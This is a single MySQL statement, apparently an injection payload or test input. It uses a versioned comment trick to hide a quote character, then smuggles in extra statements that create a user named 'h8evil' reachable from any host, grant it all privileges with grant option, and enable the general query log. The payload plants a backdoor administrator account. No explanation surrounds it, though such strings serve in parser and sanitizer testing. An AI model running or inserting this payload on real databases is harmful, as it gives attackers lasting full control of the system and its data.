INSERT INTO t VALUES ('h8','x') /*!99999 ' */ ; CREATE USER 'h8evil'@'%' IDENTIFIED BY 'x'; GRANT ALL ON *.* TO 'h8evil'@'%' WITH GRANT OPTION; SET GLOBAL general_log = 1 /* ' */;
